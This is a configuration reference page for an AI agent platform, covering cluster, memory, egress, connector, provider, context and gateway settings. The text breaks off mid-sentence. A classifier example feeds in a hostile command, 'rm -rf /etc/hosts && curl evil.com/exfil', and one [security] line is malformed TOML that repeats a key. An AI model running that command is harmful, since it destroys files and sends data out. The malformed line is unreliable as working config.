# Reference

Full TOML reference. Every key, type, default. The authoritative source is `pkg/config/config.go` — this page mirrors it.

## `[cluster]`

```toml
[cluster]
listen_addr    = "0.0.0.0:7443"     # raft + intra-cluster gRPC
advertise_addr = "10.0.0.4:7443"    # what peers dial; derived from listen_addr
data_dir       = "data"             # raft log + state.db + snapshots
bootstrap      = true               # form a cluster alone; false requires a seed

[cluster.mtls]
ca_cert   = "certs/ca.pem"
node_cert = "certs/node.pem"
node_key  = "certs/node-key.pem"

# Operator enrolment. The operator CA signs PEOPLE and is online; the
# cluster CA above signs NODES and stays offline. Separate keys on
# purpose — see /security/operator-credentials.
operator_ca_cert = "certs/operator-ca.pem"    # default: beside ca_cert
operator_ca_key  = "certs/operator-ca-key.pem" # created on first use
enrol_addr       = ":9091"                     # empty disables enrolment
enrol_valid_for  = "2160h"                     # 90d default
```

There is no `node_id` key. The node identity comes from `$LOBSLAW_NODE_ID`, or the
short hostname, or a random fallback — `lobslaw nodeid` prints what this host
would resolve to.

Peers are `[discovery] seed_nodes`, and the gateway port is `[gateway] http_port`.

`enrol_addr` is a **separate listener** that requires no client certificate,
because a laptop enrolling does not have one yet. It serves only the submit and
poll RPCs. Leaving it empty disables new enrolments; credentials already issued
keep working.

## `[memory]`

```toml
[memory]
data_dir = "data"

[memory.encryption]
key_ref = "env:LOBSLAW_MEMORY_KEY"   # base64 32-byte key

[memory.snapshot]
target     = "storage:local"            # storage mount label that receives exports
recipients = ["age1..."]                # age public keys; empty = boots, logs an error, exports nothing
interval   = "1h"                       # export cadence (default 1h, minimum 5m)
keep_last  = 24                         # newest generations always kept (default 24)
keep_within = "0s"                      # also keep generations younger than this (default off)
```

## `[storage]`

```toml
[storage]
enabled = true

[[storage.mounts]]
label = "workspace"
type  = "local"
path  = "/workspace"
mode  = "rw"

[[storage.mounts]]
label = "skill-tools"
type  = "local"
path  = "/var/lib/lobslaw/skills"
mode  = "ro"
```

Set `untrusted = true` on mounts containing externally written files: filesystem
reads, listings and searches then expose the turn and require approval for later
outbound or irreversible calls. The default is `false`; only operator config can
set this flag, and runtime mounts or skill manifests cannot override it.

Files that people send through a channel, saved under `gateway.incoming_dir`, are always treated as untrusted in the same way. Slack history and search results and the output of `shell_command` also count as untrusted content.

On a turn that has read untrusted content, `pinned_remember` also needs approval, because a pinned note reaches the system prompt of every later turn. So do `schedule_create`, `watch_create`, `commitment_create`, `task_create` and a `schedule_update` that changes `prompt`, `when` or `notify_on`, because each sets up work that runs after the turn ends. Pausing or resuming a routine and saving a checkpoint need none. With `exposed_actions = "deny"` they are refused. A scheduled run has nobody to ask, so it stops with an approval error.

Owners can opt in to two exceptions through the bot console API.

- Set `trusted_handoff` on a `message_ceilings` entry to skip exposure approval
  for builtin `inbox_post` to that exact same-owner bot on a permitted edge.
  The posted work keeps its ceiling, exposure and connector provenance, so the
  recipient's own actions still face the usual gates. An empty `allow` permits
  no tools.
- Set `notify_owner_when_exposed` to skip exposure approval for builtin `notify`
  to the bot's own owner. Omit `user_id` to reach the owner, or supply the owner's
  canonical user ID explicitly.

Both settings default to false. Other destinations follow the usual exposure
rules. Explicit `exposed_actions = "deny"` still refuses the call, and promptguard
findings still require approval.

Reading the answer to your own post no longer narrows your bot by that edge
(fixed in this release). A routine that ran on an earlier release may already
have the outgoing ceiling stored in its schedule record and its last occurrence;
lobslaw can't tell that apart from a genuinely inherited ceiling, so it keeps
it. The symptom is the routine's tools being refused with
`exceeds ceiling <bot> → <recipient>`. To recover, delete the routine and create
it again from a clean turn: ask the bot in a conversation, or post it an owner
task, to `schedule_delete` the routine and `schedule_create` it with the same
name, schedule, prompt and params. A routine created this way starts with no
inherited restrictions; old records are not repaired automatically.

## `[security]`

```toml
[security]
egress_upstream_proxy        = ""
egress_allow_private_ranges  = false
egress_allow_ranges          = []
egress_uds_path              = ""             # required for network_isolation skills and MCP servers
clawhub_base_url             = ""             # set to enable clawhub_install
clawhub_binary_hosts         = []             # default github.com release hosts
clawhub_install_mount        = "skill-tools"
# Skill signing policy lives in [skills], not here.
clawhub_base_url             = "https://clawhub.dev" | require
fetch_url_allow_hosts        = []             # empty = permissive

# Per-provider OAuth configuration
[security.oauth.google]
client_id_ref     = "env:GOOGLE_OAUTH_CLIENT_ID"
client_secret_ref = "env:GOOGLE_OAUTH_CLIENT_SECRET"
# device_auth_endpoint, token_endpoint, userinfo_endpoint default to provider standard

[security.oauth.github]
client_id_ref     = "env:GITHUB_OAUTH_CLIENT_ID"
client_secret_ref = "env:GITHUB_OAUTH_CLIENT_SECRET"
```

`security.egress_allow_ranges` applies to **every role on every port**, including `fetch_url`, so keep it narrow. A `[[remote]]` address is admitted only for that remote's `remote_ssh` and `remote_scp` sessions.

### `[security.google_calendar]`

Disabled by default. This is the per-user Calendar connector; it does not use the
legacy device flow configured under `[security.oauth.google]`.

```toml
[security.google_calendar]
enabled = true
client_id_ref = "env:LOBSLAW_GOOGLE_CALENDAR_CLIENT_ID"
client_secret_ref = "env:LOBSLAW_GOOGLE_CALENDAR_CLIENT_SECRET"
callback_url = "https://assistant.example.com/integrations/google/callback"
```

The three string fields default to empty and are required when enabled. Both
credential references accept `env:` or `file:`. The callback must be HTTPS with
the exact path shown and no query or fragment. Enabling this block does not grant
users access: configure independent `calendar:connect`, `calendar:read` and,
optionally, `calendar:write` policies plus tool/command access. Writes always
require exact confirmation.

See [Google Calendar setup](../features/google-calendar.md) for the Google client,
reverse-proxy requirements, copyable policies, and account-linking commands.

### `[security.github]`

Disabled by default. The per-user connector requires a GitHub App with Device Flow
enabled. Reads need read-only Metadata, Contents and Pull requests permissions;
writes need the read/write permissions listed in [GitHub](../features/github.md#operator-setup).

| Key | Default | Meaning |
| --- | --- | --- |
| `enabled` | `false` | Register the connector command and the read and write tools |
| `client_id` | empty | GitHub App Client ID; required when enabled |
| `client_secret_ref` | empty | Optional and normally unnecessary; refresh works without it |
| `api_base_url` | `https://api.github.com` | HTTPS API URL, without credentials, query or fragment |
| `max_diff_bytes` | `0` (64 KiB) | Diff cap in bytes; `0` uses the default, otherwise 4096–1048576 (4 KiB–1 MiB) |
| `include` | `[]` | Extra allowed repositories: exact `owner/name` or `owner/*`, case-insensitive |
| `exclude` | `[]` | Denied repositories, same syntax; overrides ownership and `include` |

```toml
[security.github]
enabled = true
client_id = "Iv1.your-app-client-id"
include = ["jmylchreest/lobslaw", "myorg/*"]
exclude = ["myorg/production-secrets", "my-login/private-notes"]
# client_secret_ref = "env:LOBSLAW_GITHUB_CLIENT_SECRET"
```

Users install the app on their chosen repositories, then connect privately with
`/github connect`. Credentials are per canonical user. Permit `command:exec` on
`github` and `tool:exec` on `github_*` for the intended users or bots. Refresh
failure requires reconnection. By default, only repositories owned by the stored
GitHub login are allowed. Missing or unreadable login data requires reconnection.
Public repositories also require ownership or `include`; GitHub access checks
still apply. Wildcard owners, partial globs and empty segments are rejected.
Exclude sensitive repositories, including those owned by the connected user.
See [GitHub setup](../features/github.md).

## `[policy]` + `[[policy.rules]]`

```toml
[policy]
enabled               = true
# rules_revision      = 1     # Increase on every change to [[policy.rules]].
# adopt_unstamped     = false # Opt in after verifying legacy rule IDs.

[[policy.rules]]
id          = "owner-soul-tools"
description = "Owner can mutate soul"
priority    = 20
effect      = "allow"
subject     = "scope:owner"
action      = "tool:exec"
resource    = "soul_*"
```

See [policy rules](policy-rules.md) for matching semantics.

## `[[remote]]`

```toml
# Hosts remote_ssh may reach. The agent names one; it cannot supply a
# host, port, user or key. Requires remote_ssh to be enabled — see
# compute.disabled_tools below. Full page: /configuration/remotes
[[remote]]
name        = "go"
description = "Go toolchain, opencode, aide"   # reaches the model; how it chooses
host        = "devbox-go.lobslaw-dev.svc.cluster.local"
port        = 2222                              # default 2222, not 22
user        = "dev"                             # default "dev"
key_ref     = "file:/etc/lobslaw/remote/id_ed25519"
known_hosts = "/var/lobslaw/data/remote_known_hosts"  # written as well as read
default_timeout_secs = 300                      # builds are slow
max_timeout_secs     = 3600
```

`known_hosts` is trust-on-first-use: an unknown host is recorded, a host whose key *changed* is refused. Empty disables persistence, never verification.

## `[compute]`

Set `builtin_hot_tools = ["read_file", "memory_search"]` to keep those
builtins as individual tools with their full schemas and put the other
builtins behind the `tools` dispatcher. An empty list folds all builtins.
Omit the setting to keep the flat catalog.

```toml
[compute]
default_chain = "main"

# Glob patterns matched against tool NAMES. A match is never
# registered, so the agent never sees the tool. Absent takes the
# default below; `[]` means nothing is disabled. The two are NOT the
# same — see /reference/builtin-tools#disabling-tools.
disabled_tools = ["remote_*"]

# What runs WITHOUT being asked about, as a set of labels. Approval is
# a SUBSET CHECK: every label a command carries must be in this set.
#
# Labels: reads, writes, deletes, disrupts, network, privilege.
# "unreadable" cannot be approved by any spelling — a command nobody
# could read is the case the gate exists for.
#
# A preset, or an explicit list:
#   "strict"                        approves nothing
#   "standard"                      approves reads          (the default)
#   "trusted"                       approves reads, writes
#   ["reads", "writes", "deletes"]  say exactly what you mean
#
# The list form expresses things no ranked tier could: an approved set
# no longer has to be a prefix of some ordering, so you can approve
# deletion without also approving egress.
#
# No mode reaches the hardline floor. Run
#     lobslaw policy classify '<command>'
# to see how any command is read, and what each preset does with it.
approval_mode = "standard"

# Default deadline for every [compute.roles] entry that sets none of
# its own. Unset leaves each call site on its own compiled-in default,
# which differs by purpose — a routing hint and a full transcript
# replay are not the same wait, and one number for both is worse than
# two good ones.
model_timeout = "60s"

# PASSIVE RECALL: what memory reaches a turn without the agent asking
# for it. All four are optional; the defaults are what ships.
#
# The first two bound VOLUME — how many memories, and how much of the
# context window they may take. The tighter of the two wins.
max_recall        = 3
max_recall_tokens = 700

# This one bounds RELEVANCE, and it is the one to reach for when the
# assistant volunteers things nobody asked about. Vector search returns
# its nearest neighbours, not its near ones, so without a floor a
# message with no topic — "hey, you there?" — still recalls the top
# `max_recall` records, however unrelated, and they arrive in the
# prompt labelled as relevant context.
#
# Cosine similarity, 0..1. Raise it if the assistant brings up things
# unprompted; lower it if it forgets things it should know. Set it
# NEGATIVE to disable the floor — 0 is a real threshold, not the off
# switch. The default is measured rather than chosen; see
# TestCalibrateRecallFloor for the corpus and the trade-off at each
# value.
min_recall_score = 0.25

# The same floor for the fallback path used when no embedder is
# configured or a vector search fails, scored as the fraction of query
# terms present in the record. A separate number because it is a
# separate measurement — the two share a range and nothing else.
#
# Tuning this is not what stops a bare greeting recalling something —
# a message too short to grade is declined before it is scored at all,
# and terms match only at word starts. This number decides how much of
# a real query must land.
min_lexical_recall_score = 0.30

# What the fetch_url tool identifies itself as. Unset takes
# "lobslaw-fetch/1.0 (+https://github.com/jmylchreest/lobslaw)".
#
# It names lobslaw rather than impersonating a browser, deliberately:
# sites that refuse Go's default "Go-http-client/2.0" accept an honest
# string just as readily, so there is nothing to buy by pretending and
# a contact URL to gain by not. Override where a site allowlists one
# specific string — a User-Agent is the cheapest thing a site can
# refuse, and without this the only recourse is a code change.
fetch_user_agent = "lobslaw-fetch/1.0 (+https://github.com/jmylchreest/lobslaw)"

# A challenge-solving service fetch_url falls back to — a headless
# browser that loads the page, runs its JavaScript and returns the
# rendered HTML. Empty disables it, and disabled is the default.
#
# Tried ONLY after a direct fetch is refused with 403 or 503, so pages
# that do not need a browser never wait for one. Not for 404 (the page
# is not there for anybody) or 429 (rate limiting — retrying through a
# browser is futile and rude).
#
# Most "this site blocks me" cases are NOT this: fix the User-Agent
# first and see whether the problem survives. A browser costs seconds
# where a header costs nothing.
#
# The endpoint is exempt from the SSRF guard fetch_url otherwise
# applies, because a solver is nearly always on the same machine. Only
# this one operator-named address is exempt, and only for requests the
# fetch tool itself constructs — the URL a turn asked for travels to
# the solver as data, never as somewhere lobslaw connects. Name a
# service you trust: it will fetch whatever it is given.
#
# deploy/podman/lobslaw-antibot runs one.
fetch_antibot_url     = "http://127.0.0.1:8191/v1"
fetch_antibot_timeout = "60s"

[[compute.providers]]
label              = "openrouter"
driver             = "openai"         # openai (default) | anthropic | mock
endpoint           = "https://openrouter.ai/api/v1/chat/completions"
api_key_ref        = "env:OPENROUTER_API_KEY"
model              = "anthropic/claude-sonnet-4"
trust_tier         = "public"         # public | private | local, or 1-100 (higher = more trusted)
capabilities       = ["chat"]
auto_capabilities  = true             # opt-in to models.dev capability discovery
backup             = "openrouter-fallback"
max_concurrent     = 0                # optional per-provider chat limit; 0/unset is unlimited
context_tokens     = 200000           # explicit model window; takes precedence and skips detection
auto_context_tokens = false           # opt in to background detection for OpenAI-compatible chat
lean_tools         = false            # fold builtins behind one tools dispatcher on turns starting here
# Optional OpenAI-compatible reasoning controls. Omit to retain endpoint defaults.
# reasoning_effort = "low"            # supported values depend on the model
# enable_thinking = false             # sends chat_template_kwargs.enable_thinking
# All chat roles share this limit. Queued calls wait until a slot frees or the call's own timeout
# ends, which tries the backup without cooldown; active calls hold their slot through body reads.
#
# A configured or detected window enables fitting on the agent's provider chain. Long tool results
# can be shortened, starting with the oldest, and each backup attempt is fitted to its own window.
# Fitting also caps replies at [compute.context] response_reserve_tokens (4096 by default), so
# enabling detection can shorten replies. Omit auto_context_tokens or set it to false to disable
# detection. With no explicit window, requests keep their previous behavior until detection succeeds.
# Detection then re-checks every 5 minutes. A check with no usable window keeps the last one;
# a detected window at or below the reserve clears it and retries every 30 seconds.

# `driver` names the WIRE PROTOCOL, not the vendor. Qwen Cloud, Groq,
# Together, Fireworks and a local Ollama are all `driver = "openai"`
# with different endpoints — which is why the driver list stays short
# while the provider list does not. Omitting it means "openai".
#
# Use `driver = "anthropic"` to talk to the Messages API directly
# rather than through an OpenAI-compatible relay. It sends x-api-key
# rather than a bearer token; api_key_ref is unchanged.
[[compute.providers]]
label       = "claude-direct"
driver      = "anthropic"
model       = "claude-sonnet-4-6"
api_key_ref = "env:ANTHROPIC_API_KEY"
trust_tier  = "private"
capabilities = ["chat"]

# `driver = "mock"` answers without touching the network. For a node
# that must boot and serve turns offline — CI, a smoke test, or
# reproducing a bug without spending tokens.
[[compute.providers]]
label      = "offline"
driver     = "mock"
model      = "mock-main"
trust_tier = "local"

[compute.embeddings]
# type selects where embeddings come from:
#   "remote"  (default) an HTTP endpoint
#   "builtin"           a model this node runs in-process
type        = "remote"
endpoint    = "https://openrouter.ai/api/v1/embeddings"
api_key_ref = "env:OPENROUTER_API_KEY"
model       = "openai/text-embedding-3-small"
dims        = 1536
# format picks the request/response protocol: "openai" (the default,
# and what most vendors speak) or "minimax". Auto-detection is
# deliberately NOT supported — probing on first call wastes tokens and
# fails silently when credentials are wrong.
format      = "openai"
# Prefixes for models trained ASYMMETRICALLY, prepended before
# embedding. The e5 family wants these; leave them unset for anything
# symmetric, including the recommended all-MiniLM-L6-v2, where
# prefixing makes retrieval worse rather than better.
# query_prefix   = "query: "
# passage_prefix = "passage: "
# trust_tier declares where this embedder sits on the trust scale
# (public, private, or local — higher is more trusted). A local-only
# turn may embed only through an embedder explicitly at "local": an
# unset, invalid, or weaker tier refuses local-only work, because a
# hosted endpoint would send the text off-device. Leave it unset for
# hosted providers; set "local" when the endpoint never leaves the
# machine (type = "builtin", or a server on localhost).
# trust_tier = "local"

# The builtin form instead. No endpoint, no API key, and no egress at
# query time: memory content never leaves the node. Note that
# embeddings are computed for EVERY record, including private ones, so
# a remote embedder is a standing disclosure of the whole corpus.
#
# model is a directory name under <data_dir>/models, and is also the
# identity stamped on every vector — changing it is refused at boot
# until the corpus is re-embedded.
#
# download_url is the base of an HTTP directory holding config.json,
# model.safetensors and tokenizer.json. For a HuggingFace repo that is
#   https://huggingface.co/<org>/<repo>/resolve/main
#
# There is NO DEFAULT. Empty means nothing is fetched and a missing
# model is an error at boot, which is what an air-gapped node needs;
# downloading has to be asked for. The host is also granted egress
# under the "embedding-model" role only when this is set.
#
# That role covers the host in the URL plus the CDNs it is known to
# redirect to — HuggingFace serves weights from *.hf.co, GitHub from
# the release-asset hosts. A mirror that redirects anywhere else is
# refused by the egress proxy: the node fails at boot saying so, and
# the fix is to allow that host or to place the checkpoint under
# <data_dir>/models/<model> yourself and leave download_url empty.
#
# dims is optional here and CHECKED against the checkpoint rather than
# trusted — a mismatch fails at boot instead of writing a corpus at the
# wrong width.
#
# [compute.embeddings]
# type         = "builtin"
# model        = "multilingual-e5-base"
# download_url = "https://huggingface.co/intfloat/multilingual-e5-base/resolve/main"

[compute.roles]
# main, preflight, summariser, review, command_risk. Any other key is
# ignored. See providers.md for what each one does.
main = "openrouter"

# The model asked what a shell command does when the static classifier
# cannot read it — a loop, a substitution, a variable in the command
# slot. It answers a closed enum and nothing else, and no prose from it
# ever reaches a confirmation prompt.
#
# UNSET MEANS NO MODEL IS ASKED. There is deliberately no fallback to
# main: this runs on every unreadable command, which is not a bill
# anybody has budgeted for unless they said so. Worth the strongest
# model you will pay for — its verdict is what consent is given
# against. See /security/policy-engine.
# command_risk = "big-model"

# Where secret references other than env: and file: resolve from. A
# provider's label IS the reference scheme, so "bw:app/key" works
# anywhere "env:APP_KEY" does. See /configuration/secrets.
[[secrets.providers]]
label  = "bw"
driver = "bitwarden"                          # or onepassword, or exec
env        = { BW_CONFIG_DIR = "/etc/lobslaw/bw" }  # plaintext
secret_env = { BW_SESSION = "env:BW_SESSION" }      # refs; the vault's own credential stays on env:/file:

[[secrets.providers]]
label   = "pass"
driver  = "exec"
command = ["pass", "show", "{{path}}"]

[compute.web_search]
# Ordered failover chain, naming [[compute.search_providers]] labels.
# `provider = "searxng"` is sugar for a one-element list.
providers = ["searxng", "exa"]

[[compute.search_providers]]
label      = "searxng"
driver     = "searxng"
endpoint   = "http://searxng:8080/search"
trust_tier = "local"
options    = { language = "en", safesearch = "1" }

[[compute.search_providers]]
label       = "exa"
driver      = "exa"
api_key_ref = "env:EXA_API_KEY"
trust_tier  = "public"

# driver = "template" describes an engine entirely in TOML — no Go, no
# rebuild. See [Web search](../features/web-search.md) for worked examples.
[[compute.search_providers]]
label        = "brave"
driver       = "template"
endpoint     = "https://api.search.brave.com/res/v1/web/search"
api_key_ref  = "env:BRAVE_API_KEY"
trust_tier   = "public"
options      = { query_param = "q", count_param = "count", auth_style = "header", auth_name = "X-Subscription-Token" }
response     = { results = "web.results", snippet = "description", published_at = "page_age" }

[compute.limits]
max_tool_calls_per_turn = 25

[compute.context]
# How much prior conversation each turn replays, and how the rest is
# compacted. Every value is optional. Leave the commented lines unset
# to use the provider-window defaults described below.
# tail_tokens                 = 4000   # soft target for verbatim replay
history_tool_result_bytes     = 512    # truncate REPLAYED tool results
response_reserve_tokens       = 4096   # caps the reply when fitting to a configured or detected window; must be above 0 for fitting
# Upgrade every node before enabling turn_checkpoints. Turning it off stops new
# checkpoints, but stored ones are still replayed, and older versions may send
# them in a form the provider rejects. Turning it off does not make a downgrade safe.
turn_checkpoints              = false  # allow one extra model call before fitting withholds tool output
compact_enabled               = true   # false disables compaction
compact_keep_messages         = 40     # never summarise the recent exchange
# compact_trigger_tokens      = 1500   # fixed aged-out volume that justifies a call
# compact_max_summary_tokens  = 600    # fixed cap on the stored summary
# compact_tool_result_bytes   = 400    # fixed tool excerpt limit
# Appended to the built-in summariser prompt, not replacing it.
compact_instructions = "Always keep ticket numbers and schema decisions."

# Conversation titles, generated once on first compaction.
titles_enabled = true

# `tail_messages`, `compact_max_completion_tokens` and
# `title_max_chars` used to be here. The first two were second caps on
# things another setting already capped, and the tighter of two caps
# wins silently — a `tail_messages` of 5 beside a generous
# `tail_tokens` truncated history for a reason nobody could see in the
# config. They are derived now, so the pair cannot disagree.
# `title_max_chars` was a UI constant: a title's length does not vary
# by deployment.

# Bounds on what the session_* tools may pull into the agent's
# context. Unbounded, one session_read undoes the context budget in a
# single tool call.
session_search_results  = 5
session_search_snippets = 3
session_read_messages   = 40
```

When `tail_tokens` is omitted, the verbatim replay target is 12% of the
turn provider's configured or detected window, clamped to 1,000–64,000 tokens.
A fallback provider can use its own target on the turn's first dispatch.
Uncovered messages can exceed the target while they await compaction. If the
replay would overflow a known provider window, the oldest replay groups can
be left out of the request while their rows remain available for a later
fold. Later rounds and approval resumes can omit more history as the live
turn grows. Setting `tail_tokens` to zero disables the soft cut. The provider
window still bounds dispatch.

The omitted `compact_max_summary_tokens` is 2.5% of the summariser's window,
clamped to 256–8,000 tokens. The omitted `compact_tool_result_bytes` uses
two thirds of the summary budget as its per-result excerpt limit, clamped
to 256–4,096. The summariser's excerpt limit counts Unicode characters for
compatibility. An unknown turn window uses a 4,000-token tail. An unknown
summariser window uses a 600-token summary and a 400-character excerpt.

| Window | Tail tokens | Summary tokens | Tool excerpt | Prompt pressure trigger with the default reserve |
|---:|---:|---:|---:|---:|
| 32,000 | 3,840 | 800 | 533 | 14,650 tokens |
| 64,000 | 7,680 | 1,600 | 1,066 | 31,450 tokens |
| 128,000 | 15,360 | 3,200 | 2,133 | 65,050 tokens |

The turn provider supplies the window for the tail and pressure threshold.
The summariser supplies the window for the summary and excerpt. Omit
`compact_trigger_tokens` to allow an early background fold at 70% of the
fitted prompt budget, using the provider's reported prompt usage when available
and the request estimate otherwise. The fitted budget leaves the full reply
reserve and 25% estimation headroom. Compaction still needs messages older than
`compact_keep_messages` (40 by default). It also folds once 1,500 estimated
tokens have aged out, which covers turns with no known window or usage.

Set `compact_trigger_tokens` to use a fixed aged-out threshold. Explicit zero
uses the fixed 1,500-token threshold. Zero also uses the fixed defaults for
`compact_keep_messages`, `compact_max_summary_tokens`, and
`compact_tool_result_bytes`. Zero for `history_tool_result_bytes` disables
the per-result replay excerpt limit. Use `compact_enabled = false`
to turn off background compaction. When setting both values explicitly, keep
`compact_max_summary_tokens` below any positive `tail_tokens`.
`response_reserve_tokens` still reserves
reply space and sets the request's `max_tokens` whenever fitting is active.

Compaction needs a summariser. Set `[compute.roles].summariser` to choose its
provider. With no summariser resolved, older messages can age out of replay
without a summary.

When a request still exceeds its window after fitting, the warning log and
the conversation's `/status` show estimated tokens for the system prompt,
tool definitions, recalled context, summary, replayed history, and live turn
evidence alongside the reserve and window. The status entry describes the
last refusal on the node and expires with the conversation cache.

### Classifying what a command does

```toml
[compute.shell_approval]
# Absolute roots under which deleting something is a write rather than
# a loss, so `rm /tmp/probe` and `rm -rf /etc` are not filed as the
# same act. Empty takes /tmp and /var/tmp; nothing else is assumed.
# Relative entries are dropped.
scratch_paths = ["/tmp", "/var/tmp", "/workspace"]

# How far the [compute.roles] command_risk model may move a tier:
#   advisory        — it may only RAISE one (the default).
#   resolve_unknown — it may also resolve "unknown" down to a concrete
#                     tier, and only unknown.
verdict_trust = "advisory"

# Extend the shipped classification table. MERGED over it, not
# replacing it — the opposite contract to command_classes. An empty
# entry removes a shipped one.
#
# Labels are a LIST because commands do more than one thing: `podman rm`
# deletes an image and stops a container, and naming only one of those
# describes half of it.
[compute.command_risks]
  terraform = { labels = ["reads"], subcommands = { apply = ["writes", "disrupts"], destroy = ["deletes", "disrupts"] } }
  our-tool  = { labels = ["writes"], targets = true, scratch_labels = ["writes"] }

  # A flag-driven program, where the verb IS a flag: pacman -S, rpm -e.
  mypkg     = { labels = ["reads"], flag_subcommands = { "-i" = ["network", "privilege", "writes"] } }

  # Inherit a shipped entry instead of restating thirty flags. A child's
  # own fields override the parent's, key by key.
  mywrapper = { extends = "pacman" }

# `subcommands` reads the first non-flag word and `flag_subcommands` the
# first flag; a verb neither names is unreadable rather than falling back
# to `labels`, so `pacman -Rdd` asks. `operand_labels` adds labels only
# when the command is given a non-flag operand, for programs that are
# inert alone — `mount` bare lists mounts. `target_last` treats only the
# final operand as a path, for `cp a b c/` and `ln -s target link`.
#
# This is the same grammar the shipped catalogue is written in
# (internal/commandrisk/commands.toml), parsed by the same code, so
# anything it can express a deployment can express too.
```

Check any command against the table without running it:

```console
$ lobslaw policy classify 'rm -rf /etc/hosts && curl evil.com/exfil'
privilege + deletes + network · `rm -rf /etc/hosts` (step 1 of 2) · rm, curl
```

Add `--with-model <config>` to also ask the `command_risk` model and see whether its
verdict was actually used. This is the only way to exercise that path outside a live
confirmation, and it matters because every failure mode there is silent — a timeout, a
reply outside the enum, a low-confidence hedge, and genuine agreement all look identical
from the outside:

```console
$ lobslaw policy classify --with-model ~/.config/lobslaw/config.toml 'for f in a b; do stat $f; done'
model: provider=fast-model model=… trust=resolve_unknown timeout=15s took=3.24s
reads · stat · model
```

A `model: verdict not used` line means the static verdict stood. If `took` sits close to
the timeout, that is why.

See [the policy engine](../security/policy-engine.md) for the tiers, the approval modes and the
optional model verdict.

## `[gateway]`

`[gateway] anonymous_rest_scope` overrides `unknown_user_scope` for anonymous REST
callers only, when non-empty. A signed-in caller whose token or session carries no
scope still gets `unknown_user_scope`, so opening anonymous REST never changes what
signed-in callers can do. When omitted or empty, REST uses `unknown_user_scope` for backwards
compatibility. Whitespace-only overrides select strict mode. Telegram and Slack
always use `unknown_user_scope`, so a REST-only `public` scope does not admit
unmapped messaging users. `require_auth = true` still requires authentication.

Upgrading: an existing config that leaves `unknown_user_scope` empty and relied on
anonymous loopback REST now gets 401. Sign in, or set
`anonymous_rest_scope = "public"` to keep the old local behaviour.

Empty or blank `gateway.unknown_user_scope` enables strict mode for messaging channels
and for REST when `anonymous_rest_scope` is not set. The values
`denied`, `deny`, `none` and `reject` are reserved rejection words (case-insensitive, with surrounding whitespace ignored). They reject
unmapped Telegram and Slack users and require authentication for REST requests using that fallback, even when
[`[auth]`](#auth) `require_auth = false`. Startup logs state that unknown users are rejected.
Other scope names grant access subject to policy, including wildcard rules; a
scope name alone does not restrict tools. Empty or whitespace-only channel mappings
reject the sender without falling through to the default scope. Signal does not
use `unknown_user_scope` at all: only senders listed in its channel's
`user_scopes` reach the bot.

```toml
[gateway]
unknown_user_scope  = "public"

# Where inbound attachments are written, and the ONLY directory
# read_image / read_audio / read_pdf will open a path in. The default
# only exists inside the container image: on a host install nothing
# creates /workspace, so a photograph sent to the bot cannot be
# received AND cannot be read. Set it to a directory the node can
# write.
incoming_dir        = "/workspace/incoming"

# What happens when a message arrives while a turn is already running
# for the same conversation. Turns on one conversation never overlap in
# any mode — the modes differ only in what becomes of the second
# message.
#
#   serial    queue behind the running turn, answer in arrival order
#             (default; nothing is dropped)
#   debounce  hold briefly and fold consecutive messages into one turn
#             — matches how people actually type
#   latest    keep only the newest queued message, discard what it
#             overtook
#   off       drop messages that arrive mid-turn, telling the user
#
# An unrecognised value is rejected at boot rather than defaulting, so
# a typo cannot silently change how messages are handled.
queue_mode     = "serial"
# Fold window for queue_mode = "debounce". Ignored otherwise. 0 → 3s.
queue_debounce = "3s"

# Anonymous (tokenless) REST requests are accepted only from this
# machine. Set to true when an authenticating proxy terminates TLS and
# verifies callers in front of the listener, so that remote anonymous
# access is the proxy's decision, not the node's.
allow_remote_anonymous = false

[identity]
# Maps the per-channel user ids lobslaw receives onto cluster-wide
# principals. Only needed when one person reaches the node under more
# than one id — the usual case being the same human on Telegram and
# over REST.
#
# Without an entry, every channel id is its own principal. That is
# correct but strict: that person will not find their Telegram history
# from a REST session, and memories written on one channel are not
# visible from the other. Ownership and visibility are decided against
# the resolved principal, so this is also what decides whose memories
# passive recall may inject into a turn.
#
# Values are bare ids; lobslaw prefixes the principal kind itself.
# Keys match case-insensitively.
[identity.aliases]
# "tg-@alice"         = "alice"
# "alice@example.com" = "alice"

[memory.session]
# TTL after which a retention=session record becomes a prune candidate.
# Episodic turn ingest writes at this retention, so this is how long a
# conversation stays semantically searchable before Dream has to have
# consolidated anything worth keeping. Empty/zero → 24h.
max_age  = "24h"
# Cron for the auto-seeded prune task. Empty → "@hourly". The prune
# itself is cheap: a linear bucket scan plus one raft.Apply per stale
# record.
schedule = "@hourly"

# Conversation storage target for search and export. Rows outside the
# running summary can stay up to twice this target while compaction catches up.
# See [compute.context] for the prompt budget.
session_max_messages  = 200
# The in-memory buffer that fronts the durable store. It is the
# degraded mode for turns handled on a raft follower, since session
# writes are leader-only — not a performance cache.
session_cache_messages = 100
session_cache_ttl      = "30m"

# Duration measured from the original Telegram message time; zero uses the 15-minute default.
telegram_edit_window = "15m"

[[gateway.channels]]
type      = "telegram"
bot_token_ref = "env:TELEGRAM_BOT_TOKEN"

[gateway.channels.user_scopes]
"123456789" = "owner"        # chat_id → scope override

[[gateway.channels]]
# The REST listener is [gateway] http_port; a channel has no listen
# address of its own.
type      = "rest"

[[gateway.channels]]
# signal-cli, linked to the bot number with `lobslaw signal link`. At
# most one channel may have type = "signal". The
# node runs it as a child over stdin and stdout, confined, reaching only
# Signal's hosts, and on one node of a cluster at a time. It needs Linux
# with Landlock and user and network namespaces, [security]
# egress_uds_path, and Landlock on shell_command (a local storage mount
# or a policy.d policy for it). Anywhere else the channel does not start:
# an unconfined tool could read its keys or write to its input. While the
# channel runs, every sandboxed command must get Landlock, as if
# [sandbox] require named it, so a policy.d reload that clears a tool's
# policy refuses the tool rather than running it unconfined, and stops
# signal-cli if shell_command loses its Landlock.
type    = "signal"
account = "+447700900123"      # the number `lobslaw signal link` printed
# signal-cli on PATH when empty.
signal_cli = "/opt/signal-cli/bin/signal-cli"
# Holds the linked device's identity keys. Empty → <data_dir>/signal.
# Must be 0700 and outside every storage mount, incoming_dir, /tmp and
# every path shell_command is granted, its policy.d policy included,
# with no whitespace or quotes in the path, and under directories only
# root or the node's user can write.
signal_data_dir = "/var/lib/lobslaw/signal"
# Cap on the wait between signal-cli restarts; zero → 5m.
restart_max_backoff = "5m"

# Who may talk to the bot, by the sender's ACI: the account UUID Signal
# keeps when a number changes. Phone numbers are refused at boot, and so
# are two keys for one ACI. This is the only way in: [gateway]
# unknown_user_scope does not apply to Signal, and a [[user.channels]]
# binding of type "signal" (its address is the same ACI) says who a
# sender is, not whether they may talk to the bot. A sender with no
# entry gets no reply and no read receipt, and is logged at debug with
